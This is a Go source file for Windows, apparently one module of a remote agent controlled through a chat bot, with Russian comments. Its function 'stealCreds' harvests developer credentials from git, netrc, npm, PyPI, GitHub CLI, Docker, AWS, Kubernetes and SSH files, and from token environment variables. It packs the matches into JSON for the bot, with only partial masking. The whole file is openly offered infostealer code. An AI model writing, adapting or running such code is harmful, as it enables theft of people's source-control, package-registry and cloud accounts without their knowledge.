//go:build windows

package agent

// Креды разработчика: git, пакетные менеджеры, CLI-токены. Возвращает JSON-строку
// «путь → строки» с маскировкой середины секретов, чтобы удобно листать в боте.

import (
	"encoding/json"
	"os"
	"path/filepath"
	"regexp"
	"strings"
)

// файлы и массивы строк-шаблонов (какие строки интересны)
type credTarget struct {
	Path    string
	Pattern *regexp.Regexp
}

var tokenRe = regexp.MustCompile(
	`(?i)(gh[pousr]_[A-Za-z0-9]{20,}|github_pat_[A-Za-z0-9_]{20,}|glpat-[A-Za-z0-9_-]{20,}|` +
		`xox[abposr]-[A-Za-z0-9-]{10,}|sk-[A-Za-z0-9]{20,}|AKIA[0-9A-Z]{16}|` +
		`(?i:token|secret|password|passwd|pwd|api[_-]?key)\s*[=:]\s*\S+)`)

func credTargets() []credTarget {
	home, _ := os.UserHomeDir()
	app := os.Getenv("APPDATA")
	var out []credTarget
	add := func(p string) {
		if p == "" {
			return
		}
		out = append(out, credTarget{Path: p, Pattern: tokenRe})
	}
	if home != "" {
		add(filepath.Join(home, ".git-credentials"))
		add(filepath.Join(home, "_netrc"))
		add(filepath.Join(home, ".netrc"))
		add(filepath.Join(home, ".npmrc"))
		add(filepath.Join(home, ".pypirc"))
		add(filepath.Join(home, ".config", "gh", "hosts.yml"))
		add(filepath.Join(home, ".docker", "config.json"))
		add(filepath.Join(home, ".aws", "credentials"))
		add(filepath.Join(home, ".kube", "config"))
		add(filepath.Join(home, ".ssh", "config"))
	}
	if app != "" {
		add(filepath.Join(app, "GitHub CLI", "hosts.yml"))
	}
	return out
}

// mask — оставить начало/конец, середину скрыть.
func maskSecret(s string) string {
	if len(s) <= 12 {
		return s
	}
	return s[:6] + "…" + s[len(s)-4:]
}

// scanTokens — строки файла, где что-то похоже на токен/пароль.
func scanTokens(path string) ([]string, error) {
	raw, err := os.ReadFile(path)
	if err != nil {
		return nil, err
	}
	if len(raw) > 512<<10 {
		raw = raw[:512<<10]
	}
	var out []string
	for _, line := range strings.Split(string(raw), "\n") {
		line = strings.TrimSpace(line)
		if line == "" || strings.HasPrefix(line, "#") {
			continue
		}
		if m := tokenRe.FindString(line); m != "" {
			out = append(out, maskSecret(line))
			if len(out) >= 40 {
				break
			}
		}
	}
	return out, nil
}

// stealCreds — все найденные креды (без env: их видно в profile/info).
func stealCreds() (string, error) {
	found := map[string][]string{}
	for _, t := range credTargets() {
		if strings.Contains(t.Path, ".git-credentials") || strings.Contains(t.Path, "netrc") {
			// целиком: там всегда секреты
			if lines, err := scanTokens(t.Path); err == nil && len(lines) > 0 {
				found[t.Path] = lines
			}
			continue
		}
		if lines, err := scanTokens(t.Path); err == nil && len(lines) > 0 {
			found[t.Path] = lines
		}
	}
	// интересные переменные окружения
	env := map[string]string{}
	for _, k := range []string{"GITHUB_TOKEN", "GH_TOKEN", "GITLAB_TOKEN", "AWS_ACCESS_KEY_ID",
		"NPM_TOKEN", "NODE_AUTH_TOKEN", "TELEGRAM_BOT_TOKEN", "OPENAI_API_KEY", "DOCKER_AUTH_CONFIG"} {
		if v := os.Getenv(k); v != "" {
			env[k] = maskSecret(v)
		}
	}
	out := map[string]any{"files": found, "env": env}
	b, err := json.Marshal(out)
	if err != nil {
		return "", err
	}
	return string(b), nil
}
